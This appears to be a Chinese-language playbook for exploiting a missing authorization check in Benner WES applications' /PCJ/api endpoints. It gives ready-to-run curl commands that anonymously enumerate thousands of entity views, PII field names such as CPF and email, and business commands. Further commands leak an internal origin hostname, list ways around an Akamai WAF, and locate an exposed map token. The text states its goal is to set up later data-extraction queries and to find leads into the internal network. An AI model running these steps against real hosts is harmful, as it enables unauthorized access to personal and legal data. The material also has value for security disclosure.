# Benner WES /PCJ/api 未授权元数据面：全量实体视图 + 字段模型 + 业务命令 + 内部源站主机名

## 结论
`/PCJ/api/views` 及其 fields/commands/lookup 子端点对匿名请求放行：

- 全量实体视图清单（本例 **5,153 项 / 161,336 字节**），命名形如
  `GN_PESSOAS.GRID`、`PR_PARTEQUALIFICACAO.LOOKUP`、`PR_PROCESSOS`、`PESSOA`、`CLIENTE`、`PARTE`、
  `VC_CONTRATOSCLIENTES.PROCESSO.FORM`、`K9_GSB_FJ_DEPOSITOJUDICIAIS.DOSSIE.GRID` 等
- 任意视图的**字段元数据**：`GET /PCJ/api/views/GN_PESSOAS.GRID/fields/a`
  → 11 列，含 `CNPJ(CGC)`、`CPF(CPFNUMERO)`、`E-mail(EMAIL)`、`Nome(NOME)`、`Matrícula(MATRICULA)` 等 PII 列名
- 任意视图的**业务命令**：`GET /PCJ/api/views/GN_PESSOAS.GRID/commands/`
  → `New`、`Save`、`CMD_IMPORTARPESSOAS`（Importar pessoas legado）、`CMD_PAGAMENTOSPESSOA`
- 404 信封回显**内部源站主机名**：`https://pcjintsvc.<corp>/PCJ/api/views/...`

同 host 的 `/PCJ/api/pages` 返回 401、`/PCJ/SiteSettings/EnvironmentInfoSummary.aspx` 302 → `/PCJ/Login`，
说明是**控制器级授权遗漏**，不是整站无鉴权。

价值不在数据行（未取到 PII/业务行），而在于：
① 精确标定数据模型（人员、联系方式、客户合同、诉讼流程、司法存款等实体命名）；
② 提供后续 DynamicQuery / GetGrid 取数接口的构造参数（视图名 + 字段名 + 命令名）；
③ 内部源站主机名作为内网面线索。

## 前置条件
- Benner WES 系应用，路径前缀 `/PCJ/`，公网可达。
- 无需账号、Cookie、Authorization、mTLS、API key。
- 普通浏览器 UA 即可过前置 WAF（本例 Akamai）；Akamai 对带 SQLi 特征的请求会 403，正常 GET 放行。
- 本机挂代理时 `curl -sk --noproxy '*'`（requests 用 `trust_env=False`），否则代理页会造出假 200/假 401。

## 1) 一击定性：全量视图清单
```bash
curl -sk --noproxy '*' -A 'Mozilla/5.0 ... Safari/604.1' -D hdr.txt \
  https://<HOST>/PCJ/api/views -o views.json
```
判据：
- HTTP 200，`content-type: application/json; charset=utf-8`
- body 是 JSON 数组，元素形如 `"<VIEW>.FORM" | "<VIEW>.GRID" | "<VIEW>.LOOKUP" | "<VIEW>.DOSSIE.GRID"`
- 数量级：本例 5,153 项 / 161,336 字节
- 视图名带业务语义

## 2) filter 是 LIKE 定向枚举（不是注入点）
```bash
curl -sk --noproxy '*' "https://<HOST>/PCJ/api/views?filter=x"        # 200, 子集
curl -sk --noproxy '*' "https://<HOST>/PCJ/api/views?filter=%27"      # 200, [] —— 单引号无 SQL 报错
curl -sk --noproxy '*' "https://<HOST>/PCJ/api/views/lookup?filter=PARTE"
```
判据：`filter=` 生效；带 `'` 返回 `[]` 且无 SQL 错误 → **参数化，不要写成 SQL 注入**。

## 3) 任意视图的字段元数据（构造取数参数用）
```bash
curl -sk --noproxy '*' "https://<HOST>/PCJ/api/views/GN_PESSOAS.GRID/fields/a"
curl -sk --noproxy '*' "https://<HOST>/PCJ/api/views/GN_PESSOAS.GRID/commands/"
```
字段回显：
```json
[{"Title":"Apelido","Name":"APELIDO"},{"Title":"CNPJ","Name":"CGC"},
 {"Title":"CPF","Name":"CPFNUMERO"},{"Title":"E-mail","Name":"EMAIL"},
 {"Title":"Matrícula","Name":"MATRICULA"},{"Title":"Nome","Name":"NOME"}, ...]
```
命令回显：
```json
[{"Title":"Novo","Name":"New"},{"Title":"Salvar","Name":"Save"},
 {"Title":"Importar pessoas legado","Name":"CMD_IMPORTARPESSOAS"},
 {"Title":"Pagamentos para a pessoa","Name":"CMD_PAGAMENTOSPESSOA"}, ...]
```
注意：视图名必须带 `.LOOKUP/.GRID/.FORM` 后缀，大小写敏感；不存在则 500 `{"Message":"An error has occurred."}`。

## 4) 内部源站主机名（内网面线索）
```bash
curl -sk --noproxy '*' "https://<HOST>/PCJ/api/views/GN_PESSOAS.GRID/data"
```
404 回显：
```json
{"Message":"No HTTP resource was found that matches the request URI 'https://pcjintsvc.<corp>/PCJ/api/views/GN_PESSOAS.GRID/data'."}
```
ASP.NET Web API 默认错误信封会把后端 origin 拼进 URI。

## 5) 对照组（防止把结论写成「整站无鉴权」）
```bash
curl -sk --noproxy '*' -i https://<HOST>/PCJ/api/pages
# 401 {"Message":"Authorization has been denied for this request."}

curl -sk --noproxy '*' -i "https://<HOST>/PCJ/SiteSettings/EnvironmentInfoSummary.aspx?imp=1"
# 302 Location: /PCJ/Login?ReturnUrl=...
```

## 6) 同批匿名端点（顺带收）
`/PCJ/api/map/accesstoken` 匿名返回第三方地图 public token（属凭据，入库/上报时脱敏）。

## 失败时的常见原因
| 现象 | 原因 / 处置 |
|---|---|
| 401 Authorization has been denied | 该端点受保护；换 `/views`、`/views/<v>/fields/`、`/views/<v>/commands` 这类匿名面逐个试 |
| 500 `An error has occurred.` | 视图名拼错（必须带 `.LOOKUP/.GRID/.FORM` 后缀，大小写敏感） |
| 200 但返回 SPA index.html | 路径前缀错（WES 应用前缀随模块变，本例 `/PCJ`） |
| 403 + Akamai 页 | 请求带 SQLi 特征被 WAF 拦；去掉引号/关键字，正常 GET |
| 拉到大量条目但无字段 | 先打 `/fields/` 再构造 DynamicQuery，别直接猜字段名 |
| 本机代理下 401/000 | 加 `--noproxy '*'`；WAF 可能对高频请求降级 |